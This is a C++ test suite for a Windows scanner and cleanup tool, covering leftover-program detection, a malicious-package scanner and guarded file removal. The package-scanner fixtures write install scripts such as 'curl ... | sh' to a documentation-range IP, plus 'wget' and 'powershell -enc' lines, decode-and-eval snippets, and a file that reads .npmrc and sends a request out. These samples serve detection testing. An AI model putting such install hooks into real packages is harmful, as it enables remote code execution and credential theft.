        const int ghost = folderRow("Ghost Editor"), ghostEntry = rowOf("Ghost Editor") == ghost ? -1 : rowOf("Ghost Editor"), mystery = rowOf("Mystery Co"), live = rowOf("LiveTool"), orphan = rowOf("GoneStarter");
        check(ghost >= 0 && mystery >= 0 && live >= 0 && orphan >= 0 && ghostEntry >= 0 && field(ghostEntry, zeroday::LeftoverModel::ConfidenceRole).toString() == "high", "Leftover candidates listed, orphan uninstall entry is high");
        check(rowOf("Keeper Data") < 0 && rowOf("Microsoft") < 0 && rowOf("SvcTool") < 0 && rowOf("KeeperStart") < 0 && rowOf("Keeper Software") < 0,
              "Installed, system, service-referenced and healthy entries are not offered");
        check(field(ghost, zeroday::LeftoverModel::ConfidenceRole).toString() == "medium" && field(ghost, zeroday::LeftoverModel::BytesRole).toULongLong() == 1500 &&
              field(ghost, zeroday::LeftoverModel::FilesRole).toULongLong() == 2 && !field(ghost, zeroday::LeftoverModel::ReasonsRole).toStringList().isEmpty(),
              "Folder named like an orphaned uninstall entry: medium with size and reasons");
        check(field(mystery, zeroday::LeftoverModel::ConfidenceRole).toString() == "low", "Unmatched folder is low confidence");
        check(field(orphan, zeroday::LeftoverModel::ConfidenceRole).toString() == "high" && field(orphan, zeroday::LeftoverModel::RegistryRole).toBool(), "Run entry with a missing target is high");
        check(rowOf("Ghostware") >= 0 && field(rowOf("Ghostware"), zeroday::LeftoverModel::ConfidenceRole).toString() == "medium", "Vendor key of an orphaned entry is medium");
        check(field(live, zeroday::LeftoverModel::ProtectedRole).toBool() && !model.setSelected(live, true).isEmpty(), "Folder of a running program is protected and refuses marking");
        check(model.selectedCount() == 0, "Nothing is pre-selected");
        check(model.setSelected(mystery, true).isEmpty() && model.selectedCount() == 1 && model.selectedLow() == 1 && model.selectedBytes() == 10, "Low item can be marked one by one");
        check(model.selectHighShown() >= 1 && model.selectedLow() == 1 && !field(ghost, zeroday::LeftoverModel::SelectedRole).toBool(), "Mark-all marks only High items");
        model.setFilter("registry", "", "");
        check(model.shownCount() >= 2 && !field(0, zeroday::LeftoverModel::FolderRole).toBool(), "Registry filter shows no folders");
        model.setFilter("", "low", "");
        check(model.shownCount() >= 1 && field(0, zeroday::LeftoverModel::ConfidenceRole).toString() == "low", "Confidence filter");
        model.setFilter("", "", ""); model.clearSelection();
        check(model.selectedCount() == 0, "Clear marks");
        check(controller.summary().value("installedApps").toInt() == 2 && controller.summary().value("low").toInt() >= 1, "Leftover summary counts");
        check(!controller.coverage().isEmpty(), "Leftover coverage lists excluded items");
        check(QFileInfo::exists(programData + "/Ghost Editor/a.bin") && QFileInfo::exists(programData + "/Microsoft/m.bin") && QFileInfo::exists(installedDir + "/unins.exe"),
              "Leftover scan changed no files");
        std::atomic_bool stop{true};
        check(zeroday::runLeftoverScan(env, stop).cancelled, "Cancelled leftover scan says so");
        QDir(base).removeRecursively();
    }
    // Package scanner (PLAN.md §10, M18): inert synthetic packages only. Strings look like the patterns the
    // rules check for and decode, at most, to a harmless marker; nothing is run, required or fetched.
    {
        const auto tree = root + "/pkgscan";
        const QByteArray marker = "WkVST0RBWS1JTkVSVC1NQVJLRVI=";  // base64 of an inert marker string
        QByteArray benign;
        for (int i = 0; i < 300; ++i) benign += "var a" + QByteArray::number(i) + "=function(b){return b+" + QByteArray::number(i) + "};";
        QByteArray obfuscated;
        for (int i = 0; i < 40; ++i) obfuscated += "var _0x1a2b = " + QByteArray::number(i) + ";";
        // A project with a flagged install target; its own source is not read.
        write(tree + "/proj/package.json", R"({"name":"demo-app","version":"1.0.0","scripts":{"postinstall":"node scripts/post.js"}})");
        write(tree + "/proj/scripts/post.js", "const u = 'https://example.invalid/a.exe'; fs.writeFile('a.exe', data);");
        write(tree + "/proj/src/other.js", "eval(atob('" + marker + "'));");
        const auto nm = tree + "/proj/node_modules";
        write(nm + "/benign-lib/package.json", R"({"name":"benign-lib","version":"2.0.0"})");
        write(nm + "/benign-lib/index.js", benign);
        write(nm + "/installer-pkg/package.json", R"({"name":"installer-pkg","version":"1.0.0","scripts":{"postinstall":"curl -s http://192.0.2.1/x | sh"}})");
        write(nm + "/decoder-pkg/package.json", R"({"name":"decoder-pkg","version":"1.0.0"})");
        write(nm + "/decoder-pkg/index.js", "module.exports = eval(atob('" + marker + "'));");
        write(nm + "/zeroday-synthetic-evil-pkg/package.json", R"({"name":"zeroday-synthetic-evil-pkg","version":"1.0.0"})");
        write(nm + "/lodahs/package.json", R"({"name":"lodahs","version":"1.0.0"})");
        write(nm + "/lodahs/index.js", benign);
        write(nm + "/obf-pkg/package.json", R"({"name":"obf-pkg","version":"1.0.0"})");
        write(nm + "/obf-pkg/index.js", obfuscated);
        write(nm + "/@scope/steal/package.json", R"({"name":"@scope/steal","version":"0.1.0"})");
        write(nm + "/@scope/steal/index.js", "const p = '.npmrc'; https.request('https://example.invalid/x');");
        write(nm + "/big-pkg/package.json", R"({"name":"big-pkg","version":"1.0.0"})");
        write(nm + "/big-pkg/big.js", QByteArray(2 * 1024 * 1024, ' ') + "eval(atob('" + marker + "'));");
        write(nm + "/outer/package.json", R"({"name":"outer","version":"1.0.0"})");
        write(nm + "/outer/node_modules/inner-evil/package.json", R"({"name":"inner-evil","version":"1.0.0","scripts":{"install":"wget http://192.0.2.1/y"}})");
        write(nm + "/outer/node_modules/zeroday-synthetic-evil-pkg/package.json", R"({"name":"zeroday-synthetic-evil-pkg","version":"1.0.1"})");
        write(nm + "/.pnpm/pnpm-evil@1.0.0_abc/node_modules/pnpm-evil/package.json", R"({"name":"pnpm-evil","version":"1.0.0","scripts":{"postinstall":"powershell -enc AAAA"}})");
        write(nm + "/.bin/tool.js", "eval(atob('" + marker + "'));");  // .bin is not a package
        // Python: a .pth that executes, a clean package, and an installed distribution on the offline list.
        const auto site = tree + "/venv/Lib/site-packages";
        write(site + "/evilpth.pth", "import os\nimport base64; exec(base64.b64decode('QUJD'))\n");
        write(site + "/goodpkg/__init__.py", "def add(a, b):\n    return a + b\n");
        write(site + "/zeroday_synthetic_evil_py-0.0.1.dist-info/METADATA", "Name: zeroday-synthetic-evil-py\nVersion: 0.0.1\n");
        // Editor extensions.
        const auto ext = tree + "/home/.vscode/extensions";
        write(ext + "/zeroday.synthetic-evil-ext-1.0.0/package.json", R"({"name":"synthetic-evil-ext","version":"1.0.0"})");
        write(ext + "/pub.ok-ext-1.2.3/extension.js", benign);
        QByteArray installerBytes;
        { QFile f(nm + "/installer-pkg/package.json"); check(f.open(QIODevice::ReadOnly), "Package fixture readable"); installerBytes = f.readAll(); }
        const auto installerHash = hash(installerBytes);

        const auto iocs = zeroday::loadPackageIocs();
        check(iocs.error.empty() && iocs.entries.size() == 4 && iocs.synthetic && !iocs.as_of.empty() && !iocs.license.empty(), "Bundled IOC list loads, is labelled synthetic and carries provenance");
        const std::atomic_bool go{false};
        zeroday::PackageScanOptions options;
        options.roots = {tree};
        options.iocs = iocs;
        auto scan = zeroday::runPackageScan(options, go);
        const auto find = [&](const QString& name) -> const zeroday::PackageInfo* {
            for (const auto& p : scan.packages) if (p.name == name) return &p;
            return nullptr;
        };
        check(!scan.cancelled && scan.npmPackages == 12 && scan.pythonPackages == 2 && scan.editorExtensions == 2 && scan.projectsChecked >= 1, "Package counts: npm 12, python 2, editors 2");
        check(scan.iocEntries == 4 && scan.iocSynthetic, "Result carries the IOC list provenance");
        const auto* installer = find("installer-pkg");
        check(installer && installer->severity == zeroday::pkg::Severity::medium && installer->verdict == zeroday::pkg::Verdict::needs_review &&
              installer->rule == "package.install_script.exec" && installer->installScripts.size() == 1, "Install script that pipes curl to a shell: medium needs_review");
        check(installer && installer->files.size() == 1 && installer->files[0].sha256 == installerHash && installer->files[0].relative == "package.json", "Finding file hash is the SHA-256 of the analysed bytes");
        const auto* decoder = find("decoder-pkg");
        check(decoder && decoder->rule == "package.decode_exec" && decoder->files.size() == 1 && decoder->files[0].relative == "index.js", "eval of decoded text is a decode_exec signal on that file");
        const auto* steal = find("@scope/steal");
        check(steal && steal->rule == "package.sensitive_access_egress" && steal->severity == zeroday::pkg::Severity::medium, "Scoped package with credential path and egress");
        const auto* inner = find("inner-evil");
        const auto* pnpm = find("pnpm-evil");
        check(inner && pnpm && inner->rule == "package.install_script.exec" && pnpm->rule == "package.install_script.exec", "Nested node_modules and the pnpm store are scanned");
        const auto* project = find("demo-app");
        check(project && project->project && project->rule == "package.native_drop" && project->signalList.size() == 1 && project->files.size() == 1 && project->files[0].relative == "scripts/post.js",
              "Project: only its install target is read, never its source");
        int high = 0, ioc = 0;
        for (const auto& p : scan.packages) { high += p.severity == zeroday::pkg::Severity::high; ioc += p.iocMatch; }
        check(high == 3 && ioc == 3, "Exactly the three IOC matches (npm, Python, editor) are high");
        const auto* evil = find("zeroday-synthetic-evil-pkg");
        check(evil && evil->version == "1.0.0" && evil->verdict == zeroday::pkg::Verdict::known_malicious && evil->files.size() == 1, "Exact name and version match is known_malicious");
        check(std::count_if(scan.packages.begin(), scan.packages.end(), [](const zeroday::PackageInfo& p) { return p.name == "zeroday-synthetic-evil-pkg"; }) == 1, "The same name at another version is not a match");
        const auto* dist = find("zeroday-synthetic-evil-py");
        check(dist && dist->iocMatch && dist->ecosystem == zeroday::pkg::Ecosystem::python && dist->files.size() == 1, "Installed Python distribution on the list");
        const auto* editor = find("zeroday.synthetic-evil-ext");
        check(editor && editor->iocMatch && editor->ecosystem == zeroday::pkg::Ecosystem::editor_extension, "Editor extension on the list");
        const auto* pth = find("evilpth");
        check(pth && pth->rule == "package.python.pth_exec" && pth->severity == zeroday::pkg::Severity::medium, "Python .pth that executes decoded text");
        const auto* typo = find("lodahs");
        check(typo && typo->severity == zeroday::pkg::Severity::low && typo->rule == "package.typosquat" && typo->files.isEmpty(), "Typosquat-like name is a weak, file-less signal");
        const auto* obf = find("obf-pkg");
        check(obf && obf->severity == zeroday::pkg::Severity::low && obf->verdict == zeroday::pkg::Verdict::needs_review && obf->files.isEmpty(), "Obfuscation alone is low and creates no finding file");
        check(!find("benign-lib") && !find("goodpkg") && !find("pub.ok-ext") && !find("big-pkg") && !find("tool"), "Benign minified bundles, clean packages, .bin and oversized files are not flagged");
        check(scan.skippedOversized >= 1 && scan.partialPackages >= 1, "An oversized file is a coverage gap, not clean");
        check(scan.installScriptPackages >= 3, "Install scripts are counted");
        check(QFileInfo(nm + "/decoder-pkg/index.js").size() > 0 && QFileInfo(nm + "/big-pkg/big.js").size() > 2 * 1024 * 1024, "The scan changed no files");
        std::atomic_bool stop{true};
        check(zeroday::runPackageScan(options, stop).cancelled, "A cancelled package scan says so");
        options.python = false; options.editors = false;
        const auto npmOnly = zeroday::runPackageScan(options, go);
        check(npmOnly.pythonPackages == 0 && npmOnly.editorExtensions == 0 && npmOnly.npmPackages == 12, "Ecosystem switches are honoured");

        // Controller: saves findings through the existing tables, filters, counts-only notice.
        const auto pkgDb = root + "/database/packages.sqlite";
        check(zeroday::initialize_database(pkgDb).ready, "Package findings database");
        zeroday::PackageController controller(pkgDb);
        bool finished = false, complete = true;
        QString notice;
        QVariantList rows;
        QObject::connect(&controller, &zeroday::PackageController::finished, [&](bool ok, const QString& text) { finished = true; complete = ok; notice = text; });
        QObject::connect(&controller, &zeroday::PackageController::findingsReady, [&](const QVariantList& list) { rows = list; });
        check(!controller.start({tree + "/does-not-exist"}), "Package scan refuses a missing folder");
        check(controller.start({tree}) && !controller.start({tree}), "Package scan starts once");
        QElapsedTimer waitClock; waitClock.start();
        while ((!finished || rows.isEmpty()) && waitClock.elapsed() < 60000) { QCoreApplication::processEvents(); QThread::msleep(1); }
        controller.waitForIdle();
        QCoreApplication::processEvents();
        auto& model = controller.model();
        check(finished && controller.hasResult() && model.totalCount() == 12 && !complete, "Controller lists 12 flagged packages and reports the gap");
        check(!notice.contains(tree) && !notice.contains("installer-pkg") && !notice.contains(QDir::toNativeSeparators(tree)), "Finished notice has counts, not paths or names");
        check(rows.size() == 10, "Ten file findings (medium and above) were saved and announced");
        QString firstId;
        for (const auto& item : rows) {
            const auto row = item.toMap();
            if (firstId.isEmpty()) firstId = row.value("id").toString();
            check(row.value("artifactKind") == "local_file" && row.value("sha256").toString().size() == 64 && !row.value("explanation").toString().isEmpty() &&
                  (row.value("verdict") == "known_malicious") == (row.value("rule") == "package.ioc.known_malicious"), "Finding rows carry evidence, hash and rule");
        }
        {
            Db db(pkgDb);
            check(db.scalar("SELECT count(*) FROM findings").toInt() == 10 && db.scalar("SELECT count(*) FROM findings WHERE verdict='known_malicious'").toInt() == 3, "Findings saved: 10, three on the offline list");
            check(db.scalar("SELECT count(*) FROM findings WHERE indicator_tier='package-heuristic' AND evidence_grade='file-pattern' AND verdict='needs_review'").toInt() == 7, "Heuristic findings are file-pattern needs_review");
            check(db.scalar("SELECT count(*) FROM findings WHERE indicator LIKE 'lodahs%' OR indicator LIKE 'obf-pkg%'").toInt() == 0, "Weak-only packages create no finding");
            check(db.scalar("SELECT sha256 FROM file_observations WHERE observed_path LIKE '%installer-pkg%'").toString() == installerHash, "Observation stores the analysed hash");
            check(db.scalar("SELECT state FROM coverage WHERE check_id='package-scanner'").toString() == "partial", "Coverage row records the gap");
            check(db.scalar("SELECT state FROM scans WHERE configuration_json LIKE '%package_scanner_v1%'").toString() == "partial", "Scan row is partial, not completed");
        }
#ifdef Q_OS_WIN
        zeroday::ResponseController response(true, pkgDb);
        check(response.selectAction(firstId, "quarantine") && response.selection().value("sha256").toString().size() == 64, "A package finding is an eligible per-file quarantine request (nothing is quarantined here)");
#endif
        model.setFilter("python", "", "", false);
        check(model.shownCount() == 2, "Python filter");
        model.setFilter("", "ioc", "", false);
        check(model.shownCount() == 3, "Offline-list filter");
        model.setFilter("", "low", "", false);
        check(model.shownCount() == 2, "Weak-signals filter");
        model.setFilter("", "", "", true);
        check(model.shownCount() == 4, "Install-script filter (curl, wget, powershell, project)");
        model.setFilter("", "", "steal", false);
        check(model.shownCount() == 1, "Text filter");
        model.setFilter("", "", "", false);
        check(model.data(model.index(0), zeroday::PackageModel::SeverityRole).toString() == "high", "Worst first");
        {
            // Benchmark: 60 benign packages, 30 source files of about 4 KiB each.
            const auto bench = root + "/pkgbench/node_modules";
            QByteArray source;
            while (source.size() < 4096) source += "var value" + QByteArray::number(source.size()) + "=function(a){return a*2};\n";
            for (int p = 0; p < 60; ++p) {
                write(bench + "/bench-" + QString::number(p) + "/package.json", "{\"name\":\"bench-" + QByteArray::number(p) + "\",\"version\":\"1.0.0\"}");
                for (int f = 0; f < 30; ++f) write(bench + "/bench-" + QString::number(p) + "/lib/f" + QString::number(f) + ".js", source);
            }
            zeroday::PackageScanOptions benchOptions;
            benchOptions.roots = {root + "/pkgbench"};
            benchOptions.iocs = iocs;
            QElapsedTimer clock; clock.start();
            const auto benchResult = zeroday::runPackageScan(benchOptions, go);
            std::cout << "BENCH package scan of 60 packages (" << benchResult.filesScanned << " files, " << benchResult.bytesRead / 1024 << " KiB read): " << clock.elapsed() << " ms\n";
            check(benchResult.npmPackages == 60 && benchResult.filesScanned == 60 * 31 && benchResult.packages.isEmpty(), "Package benchmark fully read, nothing flagged");
            QDir(root + "/pkgbench").removeRecursively();
        }
        QDir(tree).removeRecursively();
    }
    {
        // Batch removal (M19): real actions on synthetic fixtures only, under the temporary folder.
        // Recycle Bin moves are not exercised (they would add items to the developer's real Recycle
        // Bin); the Recycle Bin path is tested through its gate (no-Recycle-Bin drives are skipped).
        namespace RM = zeroday::removal;
        const auto base = root + "/removal";
        const auto rdb = base + "/db/zeroday.sqlite3";
        check(zeroday::initialize_database(rdb).ready, "Removal journal database");
        const auto nativeOf = [](const QString& p) { return QDir::toNativeSeparators(p).toStdWString(); };
        zeroday::RemovalOptions opt;
        opt.database = rdb;
        opt.backupFolder = base + "/appdata/registry-backups";
        opt.protectedRoots = zeroday::defaultProtectedRoots();
        opt.neverInside = {rdb, opt.backupFolder};
        opt.neverContain = {QDir::homePath()};
        opt.hasRecycleBin = [](const QString&) { return true; };
        opt.registryTestParents = {"HKCU\\SOFTWARE\\ZeroDayScannerTests"};
        std::atomic_bool noCancel{false};
        const auto setTime = [](const QString& path, const QDateTime& when) {
            QFile file(path);
            check(file.open(QIODevice::ReadWrite) && file.setFileTime(when, QFileDevice::FileModificationTime), "Fixture time set: " + path);
        };
        const auto fileItem = [](const QString& path, RM::Source source) {
            zeroday::RemovalTarget t;
            t.source = source; t.target = RM::Target::file; t.path = path;
            t.root = QFileInfo(path).absolutePath(); t.bytes = static_cast<quint64>(QFileInfo(path).size());
            t.modifiedMs = QFileInfo(path).lastModified().toMSecsSinceEpoch();
            return t;
        };
        const auto run = [&](RM::Source source, RM::Mode mode, const QList<zeroday::RemovalTarget>& items, const zeroday::RemovalOptions& o) {
            return zeroday::runRemovalBatch(o, source, mode, items, noCancel);
        };
        const auto journalState = [&](const QString& target) {
            Db db(rdb); QSqlQuery q(db.db);
            q.prepare("SELECT state FROM cleanup_actions WHERE target=? ORDER BY updated_utc DESC LIMIT 1"); q.addBindValue(target);
            return q.exec() && q.next() ? q.value(0).toString() : QString();
        };
        const auto makeJunction = [&](const QString& link, const QString& target) {
            QDir().mkpath(link);
            bool made = false;
            if (HANDLE h = CreateFileW(nativeOf(link).c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
                                       FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS, nullptr); h != INVALID_HANDLE_VALUE) {
                const auto print = QDir::toNativeSeparators(target);
                const auto substitute = QString("\\??\\") + print;
                const auto subBytes = substitute.size() * 2, printBytes = print.size() * 2;
                QByteArray buffer(16 + subBytes + 2 + printBytes + 2, '\0');
                const DWORD tag = IO_REPARSE_TAG_MOUNT_POINT;
                const WORD dataSize = static_cast<WORD>(buffer.size() - 8), subOffset = 0, subLength = static_cast<WORD>(subBytes),
                    printOffset = static_cast<WORD>(subBytes + 2), printLength = static_cast<WORD>(printBytes);
                std::memcpy(buffer.data(), &tag, 4); std::memcpy(buffer.data() + 4, &dataSize, 2);
                std::memcpy(buffer.data() + 8, &subOffset, 2); std::memcpy(buffer.data() + 10, &subLength, 2);
                std::memcpy(buffer.data() + 12, &printOffset, 2); std::memcpy(buffer.data() + 14, &printLength, 2);
                std::memcpy(buffer.data() + 16, substitute.utf16(), subBytes);
                std::memcpy(buffer.data() + 16 + printOffset, print.utf16(), printBytes);
                DWORD returned = 0;
                made = DeviceIoControl(h, FSCTL_SET_REPARSE_POINT, buffer.data(), static_cast<DWORD>(buffer.size()), nullptr, 0, &returned, nullptr) != FALSE;
                CloseHandle(h);
            }
            return made;
        };

        // Plain permanent delete, then revalidation: changed size, content, time; hard link; outside the root.
        const auto files = base + "/files";
        write(files + "/plain.bin", "plain synthetic bytes");
        auto plain = fileItem(files + "/plain.bin", RM::Source::storage_usage);
        auto batch = run(RM::Source::storage_usage, RM::Mode::permanent, {plain}, opt);
        check(batch.error.isEmpty() && batch.tally.removed == 1 && !QFileInfo::exists(files + "/plain.bin"), "Permanent delete removes a confirmed file: " + batch.error);
        check(journalState(plain.path) == "removed", "Journal records the removed file");
        write(files + "/grown.bin", "12345");
        auto grown = fileItem(files + "/grown.bin", RM::Source::storage_usage);
        write(files + "/grown.bin", "123456789");
        batch = run(RM::Source::storage_usage, RM::Mode::permanent, {grown}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(files + "/grown.bin") && batch.results.value(0).reason.contains("Size"), "File whose size changed is skipped");
        write(files + "/edited.bin", "original");
        auto edited = fileItem(files + "/edited.bin", RM::Source::duplicates);
        edited.sha256 = hash("original");
        write(files + "/edited.bin", "ORIGINAL");
        setTime(files + "/edited.bin", QDateTime::fromMSecsSinceEpoch(edited.modifiedMs));
        batch = run(RM::Source::duplicates, RM::Mode::permanent, {edited}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(files + "/edited.bin") && batch.results.value(0).reason.contains("Content"), "Same size and time but different content is skipped");
        write(files + "/touched.bin", "same");
        auto touched = fileItem(files + "/touched.bin", RM::Source::old_logs);
        setTime(files + "/touched.bin", QDateTime::currentDateTimeUtc().addDays(-3));
        batch = run(RM::Source::old_logs, RM::Mode::permanent, {touched}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(files + "/touched.bin"), "File modified since listing is skipped");
        write(files + "/linked.bin", "hard linked");
        const bool linked = CreateHardLinkW(nativeOf(files + "/linked-alias.bin").c_str(), nativeOf(files + "/linked.bin").c_str(), nullptr) != FALSE;
        batch = run(RM::Source::storage_usage, RM::Mode::permanent, {fileItem(files + "/linked.bin", RM::Source::storage_usage)}, opt);
        check(!linked || (batch.tally.skipped == 1 && QFileInfo::exists(files + "/linked.bin")), "Hard-linked file is refused");
        write(files + "/locked.bin", "in use");
        {
            QFile holder(files + "/locked.bin");
            check(holder.open(QIODevice::ReadWrite), "Lock fixture opened for writing");
            batch = run(RM::Source::old_logs, RM::Mode::permanent, {fileItem(files + "/locked.bin", RM::Source::old_logs)}, opt);
            check(batch.tally.skipped == 1 && batch.results.value(0).reason.contains("In use"), "File another program writes is skipped, not forced");
        }
        check(QFileInfo::exists(files + "/locked.bin"), "In-use file is left in place");
        write(files + "/elsewhere.bin", "outside");
        auto outside = fileItem(files + "/elsewhere.bin", RM::Source::storage_usage);
        outside.root = base + "/other-root";
        batch = run(RM::Source::storage_usage, RM::Mode::permanent, {outside}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(files + "/elsewhere.bin"), "Item outside its confirmed root is refused");
        auto escaping = outside; escaping.root = files; escaping.path = files + "/sub/../elsewhere.bin";
        check(!zeroday::removalPathProblem(escaping, opt).isEmpty(), "Dot-dot path is refused");
        auto own = fileItem(rdb, RM::Source::storage_usage);
        check(!zeroday::removalPathProblem(own, opt).isEmpty(), "The app's own database is never removed");
        const auto protectedRoots = zeroday::defaultProtectedRoots();
        if (!protectedRoots.isEmpty()) {
            zeroday::RemovalTarget system; system.source = RM::Source::storage_usage; system.target = RM::Target::file;
            system.path = protectedRoots.first() + "/win.ini"; system.root = protectedRoots.first();
            check(!zeroday::removalPathProblem(system, opt).isEmpty(), "Protected Windows location refused (checked, never acted on)");
        }
        // Wrong source/target pairs never run.
        auto wrong = fileItem(files + "/elsewhere.bin", RM::Source::storage_usage); wrong.target = RM::Target::folder_tree;
        batch = run(RM::Source::storage_usage, RM::Mode::permanent, {wrong}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(files + "/elsewhere.bin"), "A page cannot remove another kind of item");

        // Recycle Bin mode on a drive without a Recycle Bin: skipped, never deleted permanently.
        auto noBin = opt; noBin.hasRecycleBin = [](const QString&) { return false; };
        batch = run(RM::Source::storage_usage, RM::Mode::recycle_bin, {fileItem(files + "/elsewhere.bin", RM::Source::storage_usage)}, noBin);
        check(batch.tally.skipped == 1 && QFileInfo::exists(files + "/elsewhere.bin") && journalState(QDir::fromNativeSeparators(files + "/elsewhere.bin")) == "skipped",
              "No Recycle Bin: skipped and journaled, never a silent permanent delete");

        // Duplicates: byte-for-byte compare with the kept copy right before acting.
        const auto dup = base + "/dupes";
        const QByteArray same(200000, 'd');
        write(dup + "/keep.bin", same); write(dup + "/copy.bin", same);
        auto copy = fileItem(dup + "/copy.bin", RM::Source::duplicates); copy.sha256 = hash(same); copy.keptPath = dup + "/keep.bin";
        QByteArray differs = same; differs[150000] = 'x';
        write(dup + "/keep.bin", differs);
        batch = run(RM::Source::duplicates, RM::Mode::permanent, {copy}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(dup + "/copy.bin") && batch.results.value(0).reason.contains("differ"), "Kept copy with different bytes refuses removal");
        QFile::remove(dup + "/keep.bin");
        batch = run(RM::Source::duplicates, RM::Mode::permanent, {copy}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(dup + "/copy.bin"), "Missing kept copy refuses removal");
        write(dup + "/keep.bin", same);
        batch = run(RM::Source::duplicates, RM::Mode::permanent, {copy}, opt);
        check(batch.tally.removed == 1 && !QFileInfo::exists(dup + "/copy.bin") && QFileInfo::exists(dup + "/keep.bin"), "Identical copy removed, kept copy stays");

        // node_modules: a junction inside is removed as a link; its target is untouched; read-only files inside the root are cleared.
        const auto project = base + "/project";
        const auto modules = project + "/node_modules";
        write(modules + "/left-pad/index.js", "module.exports = 1;");
        write(modules + "/left-pad/nested/deep/file.txt", "deep");
        write(modules + "/.bin/tool.cmd", "@echo synthetic");
        SetFileAttributesW(nativeOf(modules + "/left-pad/index.js").c_str(), FILE_ATTRIBUTE_READONLY);
        write(base + "/store/pkg/keep.js", "store content that must survive");
        const bool junctionMade = makeJunction(modules + "/linked-pkg", base + "/store/pkg");
        check(junctionMade, "Removal junction fixture created");
        zeroday::RemovalTarget tree; tree.source = RM::Source::dependency_folder; tree.target = RM::Target::folder_tree;
        tree.path = modules; tree.root = modules; tree.bytes = 100; tree.files = 3;
        auto notRegenerable = tree; notRegenerable.path = notRegenerable.root = project;
        batch = run(RM::Source::dependency_folder, RM::Mode::permanent, {notRegenerable}, opt);
        check(batch.tally.skipped == 1 && QFileInfo::exists(project + "/node_modules"), "Only catalog-defined regenerable folders are removed as a whole");
        auto rootMismatch = tree; rootMismatch.root = project;
        check(!zeroday::removalPathProblem(rootMismatch, opt).isEmpty(), "A folder item must be its own confirmed root");
        batch = run(RM::Source::dependency_folder, RM::Mode::permanent, {tree}, opt);
        check(batch.tally.removed == 1 && !QFileInfo::exists(modules), "node_modules removed permanently");
        check(!junctionMade || (batch.results.value(0).links == 1 && QFileInfo::exists(base + "/store/pkg/keep.js")), "Junction removed without touching its target");
        // A node_modules that is itself a junction is refused; its target is untouched.
        write(base + "/real-modules/a.js", "a");
        const bool rootJunction = makeJunction(project + "/node_modules", base + "/real-modules");
        if (rootJunction) {
            batch = run(RM::Source::dependency_folder, RM::Mode::permanent, {tree}, opt);
            check(batch.tally.skipped == 1 && QFileInfo::exists(base + "/real-modules/a.js"), "node_modules that is a junction is refused");
            check(RemoveDirectoryW(nativeOf(project + "/node_modules").c_str()), "Remove root junction fixture itself");
        }

        // Cache rule: only old matching files go; protected names, newer files, the folder and links stay.
        const auto cache = base + "/cache";
        write(cache + "/old.bin", "old"); write(cache + "/sub/old2.bin", "old2"); write(cache + "/new.bin", "new"); write(cache + "/settings.json", "{}");
        for (const auto* name : {"/old.bin", "/sub/old2.bin", "/settings.json"})
            setTime(cache + name, QDateTime::currentDateTimeUtc().addDays(-10));
        const bool cacheJunction = makeJunction(cache + "/linked", base + "/store");
        zeroday::RemovalTarget contents; contents.source = RM::Source::cleanup_cache; contents.target = RM::Target::folder_contents;
        contents.path = contents.root = cache; contents.nowSecs = QDateTime::currentSecsSinceEpoch();
        zeroday::cleanup::Rule rule; rule.id = "fixture.cache"; rule.app = "Fixture"; rule.min_age_days = 7; rule.processes = {"ZeroDayFixtureTool.exe"};
        contents.rule = rule;
        // The owning app is running and holds old.bin open without delete sharing: everything
        // else is cleaned, old.bin stays and is reported as in use rather than as a failure.
        auto running = opt; running.runningProcesses = [] { return QStringList{"ZeroDayFixtureTool.exe"}; };
        {
            HANDLE open = CreateFileW(nativeOf(cache + "/old.bin").c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
            check(open != INVALID_HANDLE_VALUE, "Hold a cache file open like a running app");
            batch = run(RM::Source::cleanup_cache, RM::Mode::permanent, {contents}, running);
            CloseHandle(open);
            check(batch.tally.removed == 1 && QFileInfo::exists(cache + "/old.bin") && !QFileInfo::exists(cache + "/sub/old2.bin"),
                  "Running app's cache is cleaned except the file it has open");
            check(!batch.results.isEmpty() && batch.results.first().reason.contains("in use"), "Open file reported as in use: " +
                  (batch.results.isEmpty() ? QString() : batch.results.first().reason));
            write(cache + "/sub/old2.bin", "old2"); setTime(cache + "/sub/old2.bin", QDateTime::currentDateTimeUtc().addDays(-10));
        }
        batch = run(RM::Source::cleanup_cache, RM::Mode::permanent, {contents}, opt);
        check(batch.tally.removed == 1 && !QFileInfo::exists(cache + "/old.bin") && !QFileInfo::exists(cache + "/sub/old2.bin"), "Old cache files removed");
        check(QFileInfo::exists(cache + "/new.bin") && QFileInfo::exists(cache + "/settings.json") && QFileInfo::exists(cache + "/sub"), "Newer files, settings and folders stay");
        check(!cacheJunction || (QFileInfo::exists(base + "/store/pkg/keep.js") && QFileInfo(cache + "/linked").exists()), "Cache link is kept and not followed");
        if (cacheJunction) RemoveDirectoryW(nativeOf(cache + "/linked").c_str());

        // Journal recovery after a simulated crash: never repeats an action.
        write(files + "/crash-a.bin", "a"); write(files + "/crash-b.bin", "b");
        auto crash = opt; crash.fault = zeroday::RemovalFault::after_started;
        batch = run(RM::Source::storage_usage, RM::Mode::permanent,
                    {fileItem(files + "/crash-a.bin", RM::Source::storage_usage), fileItem(files + "/crash-b.bin", RM::Source::storage_usage)}, crash);
        check(!batch.error.isEmpty() && QFileInfo::exists(files + "/crash-a.bin") && QFileInfo::exists(files + "/crash-b.bin"), "Interrupted batch stops before acting");
        check(journalState(QDir::fromNativeSeparators(files + "/crash-a.bin")) == "started" && journalState(QDir::fromNativeSeparators(files + "/crash-b.bin")) == "pending",
              "Journal keeps started and pending rows for recovery");
        write(files + "/crash-c.bin", "c");
        crash.fault = zeroday::RemovalFault::after_removed;
        batch = run(RM::Source::storage_usage, RM::Mode::permanent, {fileItem(files + "/crash-c.bin", RM::Source::storage_usage)}, crash);
        check(!QFileInfo::exists(files + "/crash-c.bin") && journalState(QDir::fromNativeSeparators(files + "/crash-c.bin")) == "started", "Crash after removal leaves a started row");
        const auto recovered = zeroday::recoverRemovalJournal(rdb);
        check(recovered.size() == 3, "Recovery reports every unfinished item");
